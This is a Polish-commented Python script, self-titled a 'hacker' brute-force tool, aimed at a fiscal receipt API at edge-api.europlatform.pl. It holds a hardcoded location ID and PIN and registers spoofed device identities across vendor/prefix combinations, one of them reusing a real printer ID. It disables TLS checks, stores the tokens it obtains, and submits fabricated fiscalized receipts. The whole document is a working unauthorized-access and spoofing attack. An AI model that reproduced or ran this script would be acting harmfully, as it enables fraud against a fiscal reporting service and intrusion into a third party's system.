#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
NEXUS HACKER - BRUTE FORCE CONFIG
"""

import json
import time
import requests
import urllib3
from datetime import datetime
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
import base64
import os
import random

# Wyłącz ostrzeżenia SSL
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

EP_URL = "https://edge-api.europlatform.pl"
LOCATION_ID = "36499"
PIN = "399975"
TOKENS_FILE = "nexus_tokens.json"

# Znane ID drukarki z PC POS (może być kluczowe)
PCPOS_PRINTER_ID = "EBT2101695501"

def encrypt(text, key_hex):
    key = bytes.fromhex(key_hex)
    iv = bytes(16)
    cipher = AES.new(key, AES.MODE_CBC, iv)
    padded = pad(text.encode('utf-8'), AES.block_size)
    return base64.b64encode(cipher.encrypt(padded)).decode('utf-8')

def save_token(mpuid, token_data):
    tokens = {}
    if os.path.exists(TOKENS_FILE):
        try:
            with open(TOKENS_FILE, 'r') as f:
                tokens = json.load(f)
        except:
            pass
    tokens[mpuid] = token_data
    with open(TOKENS_FILE, 'w') as f:
        json.dump(tokens, f, indent=2)

def try_config(vendor, mpuid_prefix, pos_num, printer_id, desc):
    mpuid = f"{mpuid_prefix}000{LOCATION_ID}{pos_num}"
    print(f"\n🧪 TEST: {desc}")
    print(f"   Vendor: {vendor}, MPUID: {mpuid}")
    
    # 1. REJESTRACJA
    payload = {
        "mp_vendor_code": vendor,
        "mpuid": mpuid,
        "location_id": LOCATION_ID,
        "source": "rad3",
        "pin": PIN
    }
    
    try:
        res = requests.post(f"{EP_URL}/v2/auth/registration", json=payload, verify=False, timeout=5)
        if res.status_code not in [200, 201]:
            print(f"   ❌ Rejestracja nieudana: {res.status_code}")
            return False
            
        data = res.json()
        token = data['token']
        key = data['crypto_key']
        print("   ✅ Zarejestrowano!")
        save_token(mpuid, {"token": token, "key": key})
        
        # 2. POTWIERDZENIE (PATCH)
        confirm_payload = payload.copy()
        enc_body = encrypt(json.dumps(confirm_payload), key)
        headers = {"Authorization": f"Bearer {token}", "Content-Type": "application/text"}
        requests.patch(f"{EP_URL}/v2/auth/registration", data=enc_body, headers=headers, verify=False)
        
        # 3. DIAGNOSTYKA
        diag_payload = {
            "mp_ver": "7.9.66.158",
            "companies": [{
                "nip": "",
                "locations": [{
                    "devices": [{
                        "mcuid": mpuid,
                        "pos_ver": "7.9.66.158",
                        "last_receipt_no": "0"
                    }],
                    "id": LOCATION_ID
                }]
            }],
            "mp_firmware_ver": "7.9.66",
            "mpuid": mpuid,
            "mp_firmware_sub_ver": "158",
            "time": str(int(time.time())),
            "mp_vendor_code": vendor
        }
        enc_diag = encrypt(json.dumps(diag_payload), key)
        requests.post(f"{EP_URL}/v2/mp/diagnostics", data=enc_diag, headers=headers, verify=False)
        print("   ✅ Diagnostyka wysłana")
        
        time.sleep(1)
        
        # 4. PARAGON
        receipt_no = str(int(time.time()))
        now = datetime.now()
        
        receipt_data = {
            "terminalUniqueNumber": mpuid,
            "radId": mpuid,
            "receiptDetails": [{
                "isReturn": False,
                "totalPositions": "1",
                "isCancelled": False,
                "quantity": "1.0000",
                "timestampDate": now.strftime("%Y.%m.%d"),
                "vat": "A",
                "timestampTime": now.strftime("%H:%M:%S"),
                "discount": "0.00",
                "isPackage": False,
                "prodCode": f"HACK_{pos_num}",
                "prodBarcode": "1234567890123",
                "price": "1.00",
                "prodName": f"TEST {desc}",
                "currency": "PLN",
                "position": "1",
                "value": "1.00",
                "receiptNumber": receipt_no,
                "group": "1"
            }],
            "receipt": [{
                "totalPositions": "1",
                "dailyReportNumber": "1",
                "timestampDate": now.strftime("%Y.%m.%d"),
                "timestampTime": now.strftime("%H:%M:%S"),
                "printerId": printer_id,
                "printoutNumber": receipt_no,
                "currency": "PLN",
                "fiscalization": "true",
                "value": "1.00",
                "cash": "1.00",
                "receiptNumber": receipt_no,
                "cardNumber": ""
            }]
        }
        
        enc_receipt = encrypt(json.dumps(receipt_data), key)
        res_r = requests.post(f"{EP_URL}/receipts/send_receipt", data=enc_receipt, headers=headers, verify=False)
        
        if res_r.status_code == 200:
            print(f"   ✅ Paragon wysłany! (Nr: {receipt_no})")
            return True
        else:
            print(f"   ❌ Błąd paragonu: {res_r.status_code}")
            return False
            
    except Exception as e:
        print(f"   ❌ Wyjątek: {e}")
        return False

def main():
    print("🚀 ROZPOCZYNAM HACKER MODE - TESTOWANIE KONFIGURACJI...")
    
    # KONFIGURACJA 1: Czyste CCI (Prefix CCI, Vendor CCI)
    try_config("CCI", "6767730000000", "0010", "NEXUS-PRINTER", "PURE_CCI")
    
    # KONFIGURACJA 2: Hybryda (Prefix INSOFT, Vendor CCI) - to co działało technicznie
    try_config("CCI", "7378837970840", "0011", "NEXUS-PRINTER", "HYBRID_CCI_INSOFT")
    
    # KONFIGURACJA 3: Spoofing (Prefix INSOFT, Vendor CCI, Printer ID z PC POS)
    try_config("CCI", "7378837970840", "0012", PCPOS_PRINTER_ID, "SPOOF_PRINTER")
    
    # KONFIGURACJA 4: Full Nexus (Vendor NEXUS - jeśli istnieje)
    try_config("NEXUS", "6767730000000", "0013", "NEXUS-PRINTER", "VENDOR_NEXUS")

if __name__ == "__main__":
    main()
